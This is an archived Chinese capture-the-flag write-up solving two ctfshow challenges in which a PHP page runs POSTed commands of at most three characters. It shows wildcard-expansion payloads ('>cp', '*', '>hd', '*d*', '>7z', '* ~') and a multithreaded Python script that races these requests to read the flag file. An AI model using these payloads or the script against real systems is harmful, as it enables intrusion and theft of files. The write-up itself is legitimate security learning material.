---
title: ctfshow三字符RCE
author: sunempty
blog_name: sunempty
blog_url: https://sun1028.top/
source_url: https://sun1028.top/2025/08/31/ctfshow%E4%B8%89%E5%AD%97%E7%AC%A6rce
published_at: '2025-08-31'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- Web
- Java
- CTF
- 学习笔记
- sunempty
summary: 极限命令执行6 题目源码 <?phperror_reporting(0);if (isset($_POS […]
license: 版权归原作者所有
content_hash: sha256:23a9a6d63ddb1a78fc1406252bc8348cd08d81b114d2fec5829359212454d654
---

> **原文标题**：ctfshow三字符RCE
> **作者 / 博客**：sunempty（[sunempty](https://sun1028.top/)）
> **原文链接**：<https://sun1028.top/2025/08/31/ctfshow%E4%B8%89%E5%AD%97%E7%AC%A6rce>
> **发布日期**：2025-08-31 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 极限命令执行6

题目源码

```
<?php
error_reporting(0);
if (isset($_POST['ctf_show'])) {
    $ctfshow = $_POST['ctf_show'];
    if (is_string($ctfshow) && strlen($ctfshow) <= 3) {
        sleep(1);
        system($ctfshow);
    }
}else{
    highlight_file(__FILE__);
}
?>
```

单纯的三字符RCE挑战，`ls`看到目录下有`flag.php`和`index.php`

注意这里`*`默认的是`flag.php`

可以通过`>`写入命令，，所以`a-f`开头的命令可以操作`flag.php`和`index.php`其中命令开头为`g-i`的命令可以操作`index.php`

所以思路是，将flag写入到`index.php`中，然后再去读取`index.php`，因为最终要读`index.php`，所以要求我们的命令要大于f小于i，其中`hd`就可以用来读取文件

```
>cp
*
>hd
*d*
```

其中`*`，Linux会把第一个列出的文件名当做命令，剩下的文件名当做参数

这边我利用虚拟机进行演示

![](./images/01.webp)

可以很清晰的看到，就不过多解释了

然后利用`hd`命令，利用`*d*`精确匹配到`hd index.php`

```
import requests
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
​
URL = "http://6fa56959-194e-4280-95f1-c1f2c4abe8ea.challenge.ctf.show/"
​
sess = requests.Session()
​
def send(p):
    try:
        r = sess.post(URL, data={'ctf_show': p}, timeout=2)
        return p, r.text
    except Exception as e:
        return p, f"[ERR] {e}"
​
print(send('>cp'))
​
HIT_MARKS = ('00000000', 'flag{', '<?php')
ROUNDS = 80
MAX_WORKERS = 36
DELAY_HD = 0.05
DELAY_READ = 0.05
​
for round_id in range(ROUNDS):
    with ThreadPoolExecutor(max_workers=MAX_WORKERS) as ex:
        futures = []
        futures.append(ex.submit(send, '*p'))
        time.sleep(DELAY_HD)

        futures.append(ex.submit(send, '>hd'))
        time.sleep(DELAY_READ)
        # 读出被覆盖后的 index.php
        futures.append(ex.submit(send, '*d*'))
​
        for f in as_completed(futures):
            p, out = f.result()
            if any(m in out for m in HIT_MARKS):
                print(f"\n[HIT] payload={p}\n{out}")
                raise SystemExit
​
    time.sleep(0.05)
​
print("未命中")
```

# 极限命令执行7

题目提示

```
提示1：flag在用户家目录里，文件名未知
提示2：可用字符是 数字、字母、特殊符号
```

题目源码

```
<?php
error_reporting(0);
​
​
#go back home , your flag is not here!
​
if (isset($_POST['ctf_show'])) {
    $ctfshow = $_POST['ctf_show'];
    if (is_string($ctfshow) && strlen($ctfshow) <= 3) {
        system($ctfshow);
    }
}else{
    highlight_file(__FILE__);
}
?>
```

由此可知，flag在`/home`目录下，但是当前执行目录是`/var/www/html`利于`7z`命令压缩文件

```
>7z
>a
>b
* ~
```

![](./images/02.webp)

![](./images/03.webp)

# 总结

题目局限性比较大，条件有些苛刻，不过也是了学到了
